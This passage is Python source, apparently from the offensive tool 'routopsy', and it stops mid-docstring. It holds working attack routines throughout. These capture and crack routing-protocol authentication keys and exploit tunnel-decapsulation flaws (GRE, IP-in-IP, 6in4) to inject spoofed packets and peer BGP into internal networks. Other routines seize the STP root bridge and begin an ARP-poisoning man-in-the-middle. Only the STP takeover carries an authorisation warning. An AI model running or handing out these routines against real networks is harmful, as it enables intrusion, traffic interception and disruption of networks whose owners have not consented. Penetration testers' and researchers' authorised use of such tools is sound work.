import argparse
import ipaddress
from routopsy import vuln_scanner
import socket
from routopsy import docker_wrapper
import os
import re
import sys
import pickle
import time
from routopsy import auth_crack
from routopsy import report

from shutil import copyfile

# The FRR `daemons` toggle file ships as package data; resolve it relative to
# this module so routopsy works when installed (not just run from its own dir).
_DAEMONS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'daemons')

from routopsy.state import user_var
from routopsy.state import vulnerable_eigrp_packets
from routopsy.state import vulnerable_hsrp_packets
from routopsy.state import vulnerable_ospf_packets
from routopsy.state import vulnerable_rip_packets
from routopsy.state import vulnerable_vrrp_packets
from routopsy.state import vulnerable_bgp_packets
from routopsy.state import vulnerable_isis_packets
from routopsy.state import routing_table

from routopsy.protocols import hsrp
from routopsy.protocols import vrrp
from routopsy.protocols import ospf
from routopsy.protocols import eigrp
from routopsy.protocols import rip
from routopsy.protocols import bgp
from routopsy.protocols import isis
from routopsy.protocols import glbp
from routopsy.state import vulnerable_glbp_packets
from routopsy import utility

import colorama
from colorama import Fore, Back, Style
colorama.init(autoreset=True)

# Maps each protocol to its John the Ripper "jumbo" format name, for the hint
# printed next to an exported hash. IS-IS has no John format.
_JOHN_FORMAT = {
    'ospf': 'net-md5',
    'rip': 'net-md5',
    'bgp': 'tcp-md5',
    'hsrp': 'hsrp',
    'eigrp': 'eigrp',
}


def run_crack(interface, pcap, wordlist, count, timeout, john_out=None):
    """Capture (or load) authenticated packets and crack their keys offline.

    pcap is read if given; otherwise we sniff live on `interface`. Recovered
    keys are printed; for anything not in the wordlist we emit a John the Ripper
    line so the work can move to a GPU rig. With `john_out`, every challenge's
    hash line is also written to that file for offline GPU cracking.
    """
    from scapy.all import rdpcap, sniff

    if pcap:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Reading packets from {}'.format(pcap))
        packets = rdpcap(pcap)
    else:
        window = timeout if timeout is not None else 30
        print(Fore.YELLOW + Style.BRIGHT + '[-]Capturing authenticated packets on {} for {}s (Ctrl-C to stop early)'.format(interface, window))
        try:
            packets = sniff(iface=interface, count=(count or 0), timeout=window, store=1)
        except KeyboardInterrupt:
            packets = []

    if wordlist:
        results = auth_crack.crack_packets(packets, wordlist)
        if not results:
            print(Fore.YELLOW + Style.BRIGHT + '[-]No crackable authentication found in the captured packets.')
        for challenge, key in results:
            header = '[{}] {} - {}'.format(challenge.protocol.upper(), challenge.source_ip, challenge.algo_label)
            if key is not None:
                print(Fore.GREEN + Style.BRIGHT + '[+]{}  KEY RECOVERED: {}'.format(header, key))
            else:
                print(Fore.RED + Style.BRIGHT + '[-]{}  key not in wordlist'.format(header))
                if challenge.john:
                    fmt = _JOHN_FORMAT.get(challenge.protocol, '?')
                    print('     john --format={}: {}'.format(fmt, challenge.john))

    if john_out:
        lines = auth_crack.export_john(packets)
        if lines:
            with open(john_out, 'w') as fh:
                fh.write('\n'.join(lines) + '\n')
            print(Fore.GREEN + Style.BRIGHT + '[+]Wrote {} John the Ripper hash line(s) to {}'.format(len(lines), john_out))
        else:
            print(Fore.YELLOW + Style.BRIGHT + '[-]No exportable hashes (IS-IS has no John format).')


def run_vxlan_scan(interface, target, overlay, vni_spec, ports, timeout):
    """Self-contained VXLAN overlay recon: sweep a VTEP's VNIs and report hits.

    A VTEP decapsulates any VXLAN packet whose VNI it serves without checking the
    outer source IP, so an encapsulated ARP probe that draws a re-encapsulated
    reply both confirms the VNI and leaks overlay IP/MACs behind the tunnel.
    """
    from routopsy.protocols import vxlan

    try:
        vnis = vxlan.parse_vni_range(vni_spec)
    except ValueError as exc:
        print(Fore.RED + Style.BRIGHT + '[-]Bad --vxlan-vni range: {}'.format(exc))
        sys.exit(1)

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]VXLAN recon against {} - {} VNI(s) on port(s) {} via {}'.format(
              target, len(vnis), ','.join(str(p) for p in ports), interface))
    if overlay:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Probing overlay subnet {}'.format(overlay))
    else:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No --vxlan-overlay given; replies are less likely without a '
              'real overlay target to ARP for.')

    def _progress(vni, port, hits):
        if hits:
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]VNI {} LIVE on udp/{}'.format(vni, port))

    results = vxlan.scan(target, vnis, overlay, interface, ports=ports, timeout=timeout,
                         progress=_progress)

    if not results:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No VNIs responded. The VTEP may serve a different range, use a '
              'different port, or filter the probe source.')
        return

    print(Fore.GREEN + Style.BRIGHT + '\n[+]Discovered {} live VNI(s):'.format(len(results)))
    for vni in sorted(results):
        hits = results[vni]
        print(Fore.GREEN + Style.BRIGHT + '    VNI {}:'.format(vni))
        overlay_hosts = sorted({(h['inner_src_ip'], h['inner_src_mac'])
                                for h in hits if h['inner_src_ip']})
        if overlay_hosts:
            for ip_addr, mac in overlay_hosts:
                print('        overlay host {} ({})'.format(ip_addr, mac))
        else:
            print('        (confirmed live; no overlay host IP/MAC leaked in the reply)')


def run_gre_scan(interface, target, overlay, inner_target, inner_src, keys, timeout,
                 outer_src=None):
    """Self-contained GRE recon: prove a tunnel endpoint decapsulates unvalidated GRE.

    Per CVE-2024-7595, many GRE endpoints decapsulate any GRE packet addressed to
    them and route the inner packet onward, without checking the outer source is
    their configured peer. We send a GRE-wrapped ICMP echo whose inner source is
    our own (reachable) address and watch for the echo reply to return
    un-encapsulated -- the signature of decapsulate-and-route.
    """
    from routopsy.protocols import gre

    # Build the inner-target list: explicit --gre-inner-target, else sweep the
    # likely hosts of --gre-overlay, else fall back to the endpoint's own IP
    # (tests decapsulate-to-local even with zero knowledge of what's behind it).
    if inner_target:
        inner_targets = [inner_target]
    elif overlay:
        inner_targets = gre.inner_probe_targets(overlay)
    else:
        inner_targets = [target]
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No --gre-inner-target/--gre-overlay; probing the endpoint IP '
              'itself. Supply an internal target for an unambiguous result.')

    src = gre._default_inner_src(interface, inner_src)
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]GRE recon against {} via {} - inner probes to {} (reply-to {})'.format(
              target, interface, ','.join(inner_targets), src))
    if keys:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Trying GRE key(s): {}'.format(', '.join(str(k) for k in keys)))

    key_list = [None] + list(keys) if keys else [None]

    def _progress(inner_dst, key, hit):
        if hit:
            keytxt = '' if key is None else ' (key {})'.format(key)
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]{} decapsulated our GRE{} - {} replied'.format(
                      target, keytxt, hit['responder']))

    hits = gre.scan(target, inner_targets, interface, inner_src=src,
                    keys=key_list, timeout=timeout, progress=_progress,
                    outer_src=outer_src)

    if not hits:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No decapsulated reply. The endpoint may validate its tunnel '
              'source (not vulnerable), require a GRE key, or filter the probe.')
        return

    print(Fore.GREEN + Style.BRIGHT +
          '\n[+]{} decapsulates unvalidated GRE (CVE-2024-7595):'.format(target))
    for h in hits:
        keytxt = 'no key' if h['key'] is None else 'key {}'.format(h['key'])
        print(Fore.GREEN + Style.BRIGHT +
              '    inner target {} -> {} answered ({})'.format(
                  h['inner_target'], h['responder'], keytxt))
    print(Fore.GREEN + Style.BRIGHT +
          '    => you can inject inner packets into the network behind {}.'.format(target))


def run_ipip_scan(interface, target, overlay, inner_target, inner_src, timeout,
                  outer_src=None):
    """Self-contained IP-in-IP recon: prove an endpoint decapsulates unvalidated IP-in-IP.

    Per CVE-2020-10136 (the IP-in-IP member of CERT/CC VU#199397), many endpoints
    decapsulate any IP-in-IP packet addressed to them and route the inner packet
    onward, without checking the outer source is their configured peer. We send an
    IP-in-IP-wrapped ICMP echo whose inner source is our own (reachable) address
    and watch for the echo reply to return un-encapsulated -- the signature of
    decapsulate-and-route. Same primitive as --gre-scan, with no GRE header or key.
    """
    from routopsy.protocols import ipip

    # Build the inner-target list: explicit --ipip-inner-target, else sweep the
    # likely hosts of --ipip-overlay, else fall back to the endpoint's own IP.
    if inner_target:
        inner_targets = [inner_target]
    elif overlay:
        inner_targets = ipip.inner_probe_targets(overlay)
    else:
        inner_targets = [target]
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No --ipip-inner-target/--ipip-overlay; probing the endpoint IP '
              'itself. Supply an internal target for an unambiguous result.')

    src = ipip._default_inner_src(interface, inner_src)
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]IP-in-IP recon against {} via {} - inner probes to {} (reply-to {})'.format(
              target, interface, ','.join(inner_targets), src))

    def _progress(inner_dst, hit):
        if hit:
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]{} decapsulated our IP-in-IP - {} replied'.format(
                      target, hit['responder']))

    hits = ipip.scan(target, inner_targets, interface, inner_src=src,
                     timeout=timeout, progress=_progress, outer_src=outer_src)

    if not hits:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No decapsulated reply. The endpoint may validate its tunnel '
              'source (not vulnerable), or filter the probe.')
        return

    print(Fore.GREEN + Style.BRIGHT +
          '\n[+]{} decapsulates unvalidated IP-in-IP (CVE-2020-10136):'.format(target))
    for h in hits:
        print(Fore.GREEN + Style.BRIGHT +
              '    inner target {} -> {} answered'.format(
                  h['inner_target'], h['responder']))
    print(Fore.GREEN + Style.BRIGHT +
          '    => you can inject inner packets into the network behind {}.'.format(target))


def run_ipip_inject(interface, target, inner_target, inner_src, spoof_src, count, listen,
                    outer_src=None):
    """Self-contained IP-in-IP injection: push an inner packet into the far network.

    Once --ipip-scan confirms an endpoint decapsulates unvalidated IP-in-IP, this
    wraps an ICMP echo in an outer IPv4 header and sends it to the endpoint, which
    routes the inner packet inward. The inner source is yours to set: your own
    (reachable) address round-trips as a live foothold; a trusted internal address
    spoofs that host onto the far segment one-way.
    """
    from routopsy.protocols import ipip

    if not inner_target:
        print(Fore.RED + Style.BRIGHT +
              '[-]--ipip-inject needs --ipip-inner-target (the inner destination).')
        sys.exit(1)

    src = spoof_src or ipip._default_inner_src(interface, inner_src)
    spoofed = bool(spoof_src)
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]IP-in-IP injection to {} via {} - inner {} -> {}{}'.format(
              target, interface, src, inner_target,
              ' (SPOOFED source)' if spoofed else ''))
    if spoofed and listen:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Spoofed source is one-way; replies route to {}, not to you. '
              '--ipip-listen will likely capture nothing.'.format(src))

    def _progress(i, total):
        print(Fore.YELLOW + Style.BRIGHT + '[-]  sent {}/{}'.format(i, total))

    result = ipip.inject(target, src, inner_target, interface,
                         count=count, listen=listen, progress=_progress,
                         outer_src=outer_src)

    print(Fore.GREEN + Style.BRIGHT +
          '[+]Injected {} IP-in-IP-encapsulated packet(s) toward {}.'.format(
              result['sent'], inner_target))
    if listen:
        if result['replies']:
            responders = sorted({r['responder'] for r in result['replies']})
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]Live foothold: {} replied ({} reply/replies) -> {} '
                  'decapsulates and routes your traffic inward.'.format(
                      ', '.join(responders), len(result['replies']), target))
        else:
            print(Fore.YELLOW + Style.BRIGHT +
                  '[-]No replies captured. The inner target may be silent, the '
                  'source unreachable (spoofed/one-way), or the endpoint filtered.')
    else:
        print(Fore.GREEN + Style.BRIGHT +
              '[+]One-way injection complete (no --ipip-listen). Capture inside the '
              'target network to confirm delivery.')


def run_sit_scan(interface, target, overlay, inner_target, inner_src, timeout,
                 outer_src=None):
    """Self-contained 6in4/SIT recon: prove an endpoint decapsulates unvalidated 6in4.

    Per CVE-2025-23018 (the IPv6-inner member of CERT/CC VU#199397), many endpoints
    decapsulate any proto-41 packet addressed to them and route the inner IPv6
    packet onward, without checking the outer source is their configured peer. We
    send a 6in4-wrapped ICMPv6 echo whose inner source is our own (reachable) IPv6
    address and watch for the echo reply to return un-encapsulated. Same primitive
    as --ipip-scan, with an IPv6 inner packet and ICMPv6.
    """
    from routopsy.protocols import sit

    # Build the inner-target list: explicit --sit-inner-target, else sweep the
    # likely hosts of --sit-overlay, else there is nothing sensible to probe.
    if inner_target:
        inner_targets = [inner_target]
    elif overlay:
        inner_targets = sit.inner_probe_targets(overlay)
    else:
        print(Fore.RED + Style.BRIGHT +
              '[-]6in4 scan needs an inner IPv6 target: supply --sit-inner-target '
              'or --sit-overlay (the IPv6 subnet behind the endpoint).')
        sys.exit(1)

    src = sit._default_inner_src(interface, inner_src)
    if not src:
        print(Fore.RED + Style.BRIGHT +
              '[-]No IPv6 source address on {}. Give --sit-inner-src an IPv6 that '
              'routes back to you (6in4 needs an IPv6 return path).'.format(interface))
        sys.exit(1)
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]6in4 recon against {} via {} - inner probes to {} (reply-to {})'.format(
              target, interface, ','.join(inner_targets), src))

    def _progress(inner_dst, hit):
        if hit:
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]{} decapsulated our 6in4 - {} replied'.format(
                      target, hit['responder']))

    hits = sit.scan(target, inner_targets, interface, inner_src=src,
                    timeout=timeout, progress=_progress, outer_src=outer_src)

    if not hits:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No decapsulated reply. The endpoint may validate its tunnel '
              'source (not vulnerable), filter the probe, or there is no IPv6 '
              'return path to {}.'.format(src))
        return

    print(Fore.GREEN + Style.BRIGHT +
          '\n[+]{} decapsulates unvalidated 6in4 (CVE-2025-23018):'.format(target))
    for h in hits:
        print(Fore.GREEN + Style.BRIGHT +
              '    inner target {} -> {} answered'.format(
                  h['inner_target'], h['responder']))
    print(Fore.GREEN + Style.BRIGHT +
          '    => you can inject inner IPv6 packets into the network behind {}.'.format(target))


def run_sit_inject(interface, target, inner_target, inner_src, spoof_src, count, listen,
                   outer_src=None):
    """Self-contained 6in4/SIT injection: push an inner IPv6 packet into the far network.

    Once --sit-scan confirms an endpoint decapsulates unvalidated 6in4, this wraps
    an ICMPv6 echo in an outer IPv4 header (proto 41) and sends it to the endpoint,
    which routes the inner IPv6 packet inward. The inner source is yours to set:
    your own (reachable) IPv6 round-trips as a live foothold; a trusted internal
    IPv6 spoofs that host onto the far segment one-way.
    """
    from routopsy.protocols import sit

    if not inner_target:
        print(Fore.RED + Style.BRIGHT +
              '[-]--sit-inject needs --sit-inner-target (the inner IPv6 destination).')
        sys.exit(1)

    src = spoof_src or sit._default_inner_src(interface, inner_src)
    if not src:
        print(Fore.RED + Style.BRIGHT +
              '[-]No IPv6 source address on {}. Give --sit-inner-src or '
              '--sit-spoof-src an IPv6 inner source.'.format(interface))
        sys.exit(1)
    spoofed = bool(spoof_src)
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]6in4 injection to {} via {} - inner {} -> {}{}'.format(
              target, interface, src, inner_target,
              ' (SPOOFED source)' if spoofed else ''))
    if spoofed and listen:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Spoofed source is one-way; replies route to {}, not to you. '
              '--sit-listen will likely capture nothing.'.format(src))

    def _progress(i, total):
        print(Fore.YELLOW + Style.BRIGHT + '[-]  sent {}/{}'.format(i, total))

    result = sit.inject(target, src, inner_target, interface,
                        count=count, listen=listen, progress=_progress,
                        outer_src=outer_src)

    print(Fore.GREEN + Style.BRIGHT +
          '[+]Injected {} 6in4-encapsulated packet(s) toward {}.'.format(
              result['sent'], inner_target))
    if listen:
        if result['replies']:
            responders = sorted({r['responder'] for r in result['replies']})
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]Live foothold: {} replied ({} reply/replies) -> {} '
                  'decapsulates and routes your traffic inward.'.format(
                      ', '.join(responders), len(result['replies']), target))
        else:
            print(Fore.YELLOW + Style.BRIGHT +
                  '[-]No replies captured. The inner target may be silent, the '
                  'source unreachable (spoofed/one-way), or the endpoint filtered.')
    else:
        print(Fore.GREEN + Style.BRIGHT +
              '[+]One-way injection complete (no --sit-listen). Capture inside the '
              'target network to confirm delivery.')


def run_gre_inject(interface, target, inner_target, inner_src, spoof_src, key,
                   count, listen, outer_src=None):
    """Self-contained GRE injection: push an inner packet into the far network.

    Once --gre-scan confirms an endpoint decapsulates unvalidated GRE, this wraps
    an ICMP echo in GRE and sends it to the endpoint, which routes the inner
    packet inward. The inner source is yours to set: your own (reachable) address
    round-trips as a live foothold; a trusted internal address spoofs that host
    onto the far segment one-way.
    """
    from routopsy.protocols import gre

    if not inner_target:
        print(Fore.RED + Style.BRIGHT +
              '[-]--gre-inject needs --gre-inner-target (the inner destination).')
        sys.exit(1)

    src = spoof_src or gre._default_inner_src(interface, inner_src)
    spoofed = bool(spoof_src)
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]GRE injection to {} via {} - inner {} -> {}{}'.format(
              target, interface, src, inner_target,
              ' (SPOOFED source)' if spoofed else ''))
    if spoofed and listen:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Spoofed source is one-way; replies route to {}, not to you. '
              '--gre-listen will likely capture nothing.'.format(src))

    def _progress(i, total):
        print(Fore.YELLOW + Style.BRIGHT + '[-]  sent {}/{}'.format(i, total))

    result = gre.inject(target, src, inner_target, interface, key=key,
                        count=count, listen=listen, progress=_progress,
                        outer_src=outer_src)

    print(Fore.GREEN + Style.BRIGHT +
          '[+]Injected {} GRE-encapsulated packet(s) toward {}.'.format(
              result['sent'], inner_target))
    if listen:
        if result['replies']:
            responders = sorted({r['responder'] for r in result['replies']})
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]Live foothold: {} replied ({} reply/replies) -> {} '
                  'decapsulates and routes your traffic inward.'.format(
                      ', '.join(responders), len(result['replies']), target))
        else:
            print(Fore.YELLOW + Style.BRIGHT +
                  '[-]No replies captured. The inner target may be silent, the '
                  'source unreachable (spoofed/one-way), or the endpoint filtered.')
    else:
        print(Fore.GREEN + Style.BRIGHT +
              '[+]One-way injection complete (no --gre-listen). Capture inside the '
              'target network to confirm delivery.')


def run_sit_connect(interface, target, local_ip, routes, disconnect):
    """Self-contained kernel-6in4 plumbing for the IPv6 routing follow-through.

    Creates (or with ``disconnect`` removes) a kernel 6in4 tunnel to the victim
    endpoint and steers the internal IPv6 target(s) through it, so Routopsy's
    normal --scan/--attack engine can peer **IPv6 BGP** over the decap with no
    engine changes. The 6in4 analogue of --ipip-connect; the inner route's source
    is pinned to our underlay IPv6 so the internal peer's replies return to us.
    """
    from routopsy.protocols import sit

    ifname = sit.sit_interface_name()

    if disconnect:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Removing kernel 6in4 tunnel {}'.format(ifname))
        if sit.tear_down_sit(ifname):
            print(Fore.GREEN + Style.BRIGHT + '[+]Removed {}'.format(ifname))
        else:
            print(Fore.RED + Style.BRIGHT +
                  '[-]Could not remove {} (already gone, or not root?).'.format(ifname))
        return

    route_list = []
    if routes:
        route_list = [r.strip() for r in str(routes).split(',') if r.strip()]

    underlay6 = sit._default_inner_src(interface)
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Bringing up kernel 6in4 {} -> {} via {} (inner src {})'.format(
              ifname, target, interface, underlay6 or '?'))
    try:
        sit.bring_up_sit(target, interface, inner_cidr=local_ip,
                         routes=route_list, name=ifname, local_underlay6=underlay6)
    except Exception as exc:
        print(Fore.RED + Style.BRIGHT +
              '[-]Failed to bring up {}: {}\n'
              '    Needs root (run under sudo) and the sit kernel module.'.format(
                  ifname, exc))
        sys.exit(1)

    print(Fore.GREEN + Style.BRIGHT + '[+]{} is up{}{}'.format(
        ifname,
        ' with {}'.format(local_ip) if local_ip else '',
        ' routing {}'.format(', '.join(route_list)) if route_list else ''))
    print(Fore.CYAN + Style.BRIGHT +
          '[+]Traffic to the routed IPv6 target(s) now goes 6in4->{} (decapsulated '
          'inward). Replies return to your underlay IPv6 un-encapsulated, so peer '
          'IPv6 BGP (TCP tolerates the asymmetry; OSPFv3 will not), e.g.:\n'
          '      sudo -E uv run routopsy --scan --attack --protocol bgp '
          '--interface {} --target <internal-v6-bgp-peer> --inject <v6-prefix>\n'
          '    When done, tear it down:\n'
          '      sudo -E uv run routopsy --sit-connect {} --sit-disconnect'.format(
              target, interface, target))


def run_ipip_connect(interface, target, local_ip, routes, disconnect):
    """Self-contained kernel-IP-in-IP plumbing for Phase 3 routing follow-through.

    Creates (or with ``disconnect`` removes) a kernel IP-in-IP tunnel to the
    victim endpoint and steers the internal target(s) through it, so Routopsy's
    normal --scan/--attack engine can peer BGP over the decap with no engine
    changes. Mirrors --gre-connect (no key).
    """
    from routopsy.protocols import ipip

    ifname = ipip.ipip_interface_name()

    if disconnect:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Removing kernel IP-in-IP tunnel {}'.format(ifname))
        if ipip.tear_down_ipip(ifname):
            print(Fore.GREEN + Style.BRIGHT + '[+]Removed {}'.format(ifname))
        else:
            print(Fore.RED + Style.BRIGHT +
                  '[-]Could not remove {} (already gone, or not root?).'.format(ifname))
        return

    route_list = []
    if routes:
        route_list = [r.strip() for r in str(routes).split(',') if r.strip()]

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Bringing up kernel IP-in-IP {} -> {} via {}'.format(
              ifname, target, interface))
    try:
        ipip.bring_up_ipip(target, interface, inner_cidr=local_ip,
                           routes=route_list, name=ifname)
    except Exception as exc:
        print(Fore.RED + Style.BRIGHT +
              '[-]Failed to bring up {}: {}\n'
              '    Needs root (run under sudo) and the ipip kernel module.'.format(
                  ifname, exc))
        sys.exit(1)

    print(Fore.GREEN + Style.BRIGHT + '[+]{} is up{}{}'.format(
        ifname,
        ' with {}'.format(local_ip) if local_ip else '',
        ' routing {}'.format(', '.join(route_list)) if route_list else ''))
    print(Fore.CYAN + Style.BRIGHT +
          '[+]Traffic to the routed target(s) now goes IP-in-IP->{} (decapsulated '
          'inward). Replies return to your underlay address un-encapsulated, so '
          'peer BGP (TCP tolerates the asymmetry), e.g.:\n'
          '      sudo -E uv run routopsy --scan --attack --protocol bgp '
          '--interface {} --target <internal-bgp-peer> --inject <prefix>\n'
          '    When done, tear it down:\n'
          '      sudo -E uv run routopsy --ipip-connect {} --ipip-disconnect'.format(
              target, interface, target))


def run_gre_connect(interface, target, local_ip, routes, key, disconnect):
    """Self-contained kernel-GRE plumbing for Phase 3 routing follow-through.

    Creates (or with ``disconnect`` removes) a kernel GRE tunnel to the victim
    endpoint and steers the internal target(s) through it, so Routopsy's normal
    --scan/--attack engine can peer a routing protocol (BGP) over the decap with
    no engine changes.
    """
    from routopsy.protocols import gre

    ifname = gre.gre_interface_name()

    if disconnect:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Removing kernel GRE tunnel {}'.format(ifname))
        if gre.tear_down_gre(ifname):
            print(Fore.GREEN + Style.BRIGHT + '[+]Removed {}'.format(ifname))
        else:
            print(Fore.RED + Style.BRIGHT +
                  '[-]Could not remove {} (already gone, or not root?).'.format(ifname))
        return

    route_list = []
    if routes:
        route_list = [r.strip() for r in str(routes).split(',') if r.strip()]

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Bringing up kernel GRE {} -> {} via {}{}'.format(
              ifname, target, interface,
              ' (key {})'.format(key) if key is not None else ''))
    try:
        gre.bring_up_gre(target, interface, inner_cidr=local_ip, key=key,
                         routes=route_list, name=ifname)
    except Exception as exc:
        print(Fore.RED + Style.BRIGHT +
              '[-]Failed to bring up {}: {}\n'
              '    Needs root (run under sudo) and the ip_gre kernel module.'.format(
                  ifname, exc))
        sys.exit(1)

    print(Fore.GREEN + Style.BRIGHT + '[+]{} is up{}{}'.format(
        ifname,
        ' with {}'.format(local_ip) if local_ip else '',
        ' routing {}'.format(', '.join(route_list)) if route_list else ''))
    print(Fore.CYAN + Style.BRIGHT +
          '[+]Traffic to the routed target(s) now goes GRE->{} (decapsulated '
          'inward). Replies return to your underlay address un-encapsulated, so '
          'peer BGP (TCP tolerates the asymmetry), e.g.:\n'
          '      sudo -E uv run routopsy --scan --attack --protocol bgp '
          '--interface {} --target <internal-bgp-peer> --inject <prefix>\n'
          '    When done, tear it down:\n'
          '      sudo -E uv run routopsy --gre-connect {} --gre-disconnect'.format(
              target, interface, target))


def run_lldp_scan(interface, timeout):
    """Self-contained passive LLDP recon: listen on an interface, report neighbours.

    LLDP (802.1AB) is announce-only -- devices multicast their own description
    roughly every 30s -- so this just sniffs and decodes. It leaks each
    neighbour's identity, model (system description), the port you are plugged
    into, management IP and VLAN membership: the map the routing attacks build
    on.
    """
    from routopsy.protocols import lldp

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Listening for LLDP on {} for {:.0f}s (announcements are ~30s apart)'.format(
              interface, timeout))

    def _progress(neighbor):
        name = neighbor.get('system_name') or neighbor.get('chassis_id') or '?'
        print(Fore.GREEN + Style.BRIGHT + '[+]LLDP neighbour: {}'.format(name))

    neighbors = lldp.sniff_lldp(interface, timeout=timeout, progress=_progress)

    if not neighbors:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No LLDP heard. The port may have LLDP disabled/filtered, or no '
              'announcement fell inside the listen window -- try a longer --scan-timeout.')
        return

    print(Fore.GREEN + Style.BRIGHT +
          '\n[+]Discovered {} LLDP neighbour(s):'.format(len(neighbors)))
    for n in neighbors:
        title = n.get('system_name') or n.get('chassis_id') or '(unnamed)'
        print(Fore.GREEN + Style.BRIGHT + '    {}'.format(title))
        if n.get('chassis_id'):
            print('        chassis id    : {}'.format(n['chassis_id']))
        if n.get('port_id'):
            port_line = n['port_id']
            if n.get('port_desc'):
                port_line += ' ({})'.format(n['port_desc'])
            print('        port          : {}'.format(port_line))
        if n.get('system_desc'):
            print('        system desc   : {}'.format(n['system_desc']))
        if n.get('capabilities'):
            print('        capabilities  : {}'.format(', '.join(n['capabilities'])))
        for addr in n.get('mgmt_addresses', []):
            print('        mgmt address  : {}'.format(addr))
        if n.get('port_vlan_id'):
            print('        port VLAN     : {}'.format(n['port_vlan_id']))
        for vlan in n.get('vlans', []):
            label = '{} ({})'.format(vlan['id'], vlan['name']) if vlan.get('name') else str(vlan['id'])
            print('        VLAN          : {}'.format(label))
        if n.get('ttl') is not None:
            print('        ttl           : {}s'.format(n['ttl']))


def run_stp_scan(interface, timeout):
    """Passive STP recon: observe the spanning tree and report the root bridge."""
    from routopsy.protocols import stp

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Listening for STP/RSTP BPDUs on {} for {:.0f}s'.format(interface, timeout))
    obs = stp.observe(interface, timeout=timeout)

    if obs['root_priority'] is None:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No BPDUs heard. STP may be disabled on this port, it may be an '
              'edge/portfast port, or BPDUs are filtered.')
        return

    root_mac = obs['root_mac']
    print(Fore.GREEN + Style.BRIGHT + '\n[+]Current root bridge: {}'.format(
        stp.format_bridge_id(obs['root_priority'], root_mac)))
    print(Fore.GREEN + Style.BRIGHT + '[+]Saw {} BPDU(s) from {} bridge(s):'.format(
        obs['bpdu_count'], len(obs['bridges'])))
    for b in obs['bridges']:
        print('    bridge {} (root path cost {}, {})'.format(
            stp.format_bridge_id(b['bridge_priority'], b['bridge_mac']),
            b['path_cost'],
            'RSTP' if b['version'] >= stp.RSTP_VERSION else 'STP'))

    our_mac = utility.get_mac_address_from_interface(interface)
    if our_mac:
        win = stp.is_superior(0, our_mac, obs['root_priority'], root_mac)
        print(Fore.GREEN + Style.BRIGHT +
              '[+]At priority 0 we ({}) {} win the root election.'.format(
                  our_mac, 'WOULD' if win else 'would NOT'))


def run_stp_takeover(interface, priority, duration, rstp=False):
    """Flagship L2 attack: claim the STP root bridge, then verify acceptance."""
    from routopsy.protocols import stp

    our_mac = utility.get_mac_address_from_interface(interface)
    if not our_mac:
        print(Fore.RED + Style.BRIGHT +
              '[!]Could not read a MAC for {} -- cannot form a Bridge ID.'.format(interface))
        sys.exit(1)

    print(Fore.RED + Style.BRIGHT +
          '[!]STP ROOT TAKEOVER is disruptive: it reshapes the live L2 topology '
          'and can black-hole or loop traffic. Only run this where you are '
          'authorised to disrupt the segment, and keep out-of-band access.')

    # Observe first so we can report the current root and predict the outcome.
    obs = stp.observe(interface, timeout=min(duration, 8.0))
    if obs['root_priority'] is not None:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Current root bridge: {}'.format(
            stp.format_bridge_id(obs['root_priority'], obs['root_mac'])))
        if not stp.is_superior(priority, our_mac, obs['root_priority'], obs['root_mac']):
            print(Fore.YELLOW + Style.BRIGHT +
                  '[-]Warning: our Bridge ID {} is NOT superior to the current root '
                  '-- lower --stp-priority to win.'.format(
                      stp.format_bridge_id(priority, our_mac)))
    else:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No existing BPDUs heard; claiming root anyway.')

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Claiming root as {} for {:.0f}s ({} BPDU every 2s)...'.format(
              stp.format_bridge_id(priority, our_mac), duration,
              'RSTP' if rstp else '802.1D'))
    sent = stp.claim_root(interface, our_mac, priority, duration, rstp=rstp)
    print(Fore.GREEN + Style.BRIGHT + '[+]Sent {} superior BPDU(s).'.format(sent))

    result = stp.verify_takeover(interface, priority, our_mac)
    if result['status'] == 'confirmed':
        print(Fore.GREEN + Style.BRIGHT +
              '[+]Takeover CONFIRMED: the segment now cites {} as root.'.format(
                  stp.format_bridge_id(priority, our_mac)))
    elif result['status'] == 'likely':
        print(Fore.GREEN + Style.BRIGHT +
              '[+]Takeover LIKELY succeeded. {}'.format(result['note'] or ''))
    else:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Takeover NOT confirmed. {}'.format(result['note'] or ''))


def run_arp_mitm(interface, victim_ip, gateway_ip, duration, report_path=None):
    """L2 on-path attack: ARP-poison a victim<->gateway path, then report.

    Establishes a transparent MITM (poison both caches + host IP forwarding),
    captures the victim's conversations while on-path, and -- the routopsy angle
    -- feeds those intercepted peers into the same network-visibility report the
